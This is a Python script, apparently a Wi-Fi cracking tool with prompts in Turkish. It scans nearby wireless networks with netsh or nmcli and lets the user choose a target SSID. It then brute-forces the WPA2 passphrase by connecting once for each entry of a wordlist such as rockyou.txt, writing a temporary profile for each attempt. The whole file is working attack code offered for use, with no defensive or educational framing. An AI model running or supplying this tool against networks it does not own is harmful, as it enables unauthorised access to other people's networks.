import subprocess
import platform
import os

DEFAULT_WORDLIST = "rockyou.txt"

def select_wordlist():
    print("\n[ Wordlist Seçimi ]")
    print("1) Varsayılan (rockyou.txt)")
    print("2) Kendi wordlist dosyam")
    print("3) wordlist_generator.py ile oluşturulanlar")
    choice = input("Seçim: ").strip()

    if choice == "1":
        if not os.path.exists(DEFAULT_WORDLIST):
            print(f"[!] {DEFAULT_WORDLIST} bulunamadı!")
            return None
        return DEFAULT_WORDLIST

    elif choice == "2":
        file_path = input("Wordlist dosya adını veya yolunu gir: ").strip()
        if not os.path.exists(file_path):
            print("[!] Dosya bulunamadı.")
            return None
        return file_path

    elif choice == "3":
        files = [f for f in os.listdir() if f.startswith("wordlist_") and f.endswith(".txt")]
        if not files:
            print("[!] Henüz oluşturulmuş wordlist bulunamadı.")
            return None
        print("\nOluşturulmuş listeler:")
        for i, f in enumerate(files, 1):
            print(f"{i}) {f}")
        try:
            idx = int(input("Seçim: ").strip()) - 1
            if 0 <= idx < len(files):
                return files[idx]
        except ValueError:
            pass
        print("[!] Geçersiz seçim.")
        return None

    else:
        print("[!] Geçersiz seçim.")
        return None


def load_passwords(file_path):
    try:
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            return [line.strip() for line in f if line.strip()]
    except Exception as e:
        print(f"[!] Wordlist okunamadı: {e}")
        return []


def scan_networks():
    system = platform.system()
    networks = []
    if system == "Windows":
        result = subprocess.check_output(
            ["netsh", "wlan", "show", "networks", "mode=Bssid"],
            encoding="utf-8", errors="ignore"
        )
        for line in result.splitlines():
            if "SSID" in line and ":" in line:
                ssid = line.split(":", 1)[1].strip()
                if ssid and ssid not in networks:
                    networks.append(ssid)
    elif system == "Linux":
        try:
            subprocess.run(
                ["nmcli", "device", "wifi", "rescan"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
            result = subprocess.check_output(
                ["nmcli", "-t", "-f", "SSID", "device", "wifi", "list"],
                encoding="utf-8", errors="ignore"
            )
            for line in result.splitlines():
                ssid = line.strip()
                if ssid and ssid not in networks:
                    networks.append(ssid)
        except FileNotFoundError:
            print("[!] Linux'ta nmcli bulunamadı.")
    else:
        print(f"[!] {system} desteklenmiyor.")
    return networks


def try_connect(ssid, password):
    system = platform.system()
    if system == "Windows":
        profile_xml = f"""
        <WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
            <name>{ssid}</name>
            <SSIDConfig>
                <SSID>
                    <name>{ssid}</name>
                </SSID>
            </SSIDConfig>
            <connectionType>ESS</connectionType>
            <connectionMode>manual</connectionMode>
            <MSM>
                <security>
                    <authEncryption>
                        <authentication>WPA2PSK</authentication>
                        <encryption>AES</encryption>
                        <useOneX>false</useOneX>
                    </authEncryption>
                    <sharedKey>
                        <keyType>passPhrase</keyType>
                        <protected>false</protected>
                        <keyMaterial>{password}</keyMaterial>
                    </sharedKey>
                </security>
            </MSM>
        </WLANProfile>
        """
        with open("temp_profile.xml", "w", encoding="utf-8") as f:
            f.write(profile_xml)
        subprocess.run(["netsh", "wlan", "add", "profile", "filename=temp_profile.xml"], stdout=subprocess.DEVNULL)
        result = subprocess.run(
            ["netsh", "wlan", "connect", f"name={ssid}"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, encoding="utf-8"
        )
        os.remove("temp_profile.xml")
        return "completed" in result.stdout.lower() or "successfully" in result.stdout.lower()

    elif system == "Linux":
        result = subprocess.run(
            ["nmcli", "device", "wifi", "connect", ssid, "password", password],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, encoding="utf-8"
        )
        return "successfully" in result.stdout.lower()
    return False


def main():
    wordlist_path = select_wordlist()
    if not wordlist_path:
        return

    passwords = load_passwords(wordlist_path)
    if not passwords:
        print("[!] Şifre listesi boş.")
        return

    print("[*] Ağlar taranıyor...")
    networks = scan_networks()
    if not networks:
        print("[!] Hiç ağ bulunamadı.")
        return

    for i, ssid in enumerate(networks, 1):
        print(f"{i}) {ssid}")

    choice = input("Bağlanmak istediğiniz ağın numarası: ").strip()
    if not choice.isdigit() or int(choice) < 1 or int(choice) > len(networks):
        print("[!] Geçersiz seçim.")
        return

    target_ssid = networks[int(choice)-1]
    print(f"[*] '{target_ssid}' için şifre denemesi başlıyor...")

    for password in passwords:
        print(f"Deneme: {password}")
        if try_connect(target_ssid, password):
            print(f"[+] Başarılı! Doğru şifre: {password}")
            return
    print("[-] Listede doğru şifre bulunamadı.")


if __name__ == "__main__":
    main()
